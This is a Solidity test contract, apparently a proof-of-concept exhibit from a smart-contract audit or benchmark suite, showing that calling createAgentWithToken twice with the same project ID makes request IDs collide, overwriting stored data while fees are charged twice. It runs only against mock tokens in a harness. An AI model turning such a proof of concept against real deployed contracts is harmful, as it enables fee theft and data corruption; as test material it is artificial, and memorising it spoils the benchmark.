// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_205_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        address user = address(0xBEEF);
        _victim(user);
        _attacker(user);

        mockToken.mint(user, 1000e18);
        vm.prank(user);
        mockToken.approve(address(blueprint), type(uint256).max);

        bytes32 pid = keccak256("l02-project");
        string memory proposal = "base64proposal";
        string memory url1 = "https://server1";
        string memory url2 = "https://server2";

        vm.prank(user);
        bytes32 r1 = blueprint.createAgentWithToken(pid, proposal, address(0), url1, address(mockToken));

        vm.prank(user);
        try blueprint.createAgentWithToken(pid, proposal, address(0), url2, address(mockToken)) returns (bytes32 r2) {
            // If the second call succeeds, the hardcoded index 0 collides the requestID
            // and overwrites the first request's stored data while fees were charged twice.
            assertEq(r1, r2, "requestIDs should collide on overwrite");
        } catch {
            revert("second call reverted: no overwrite vulnerability");
        }
    }
}
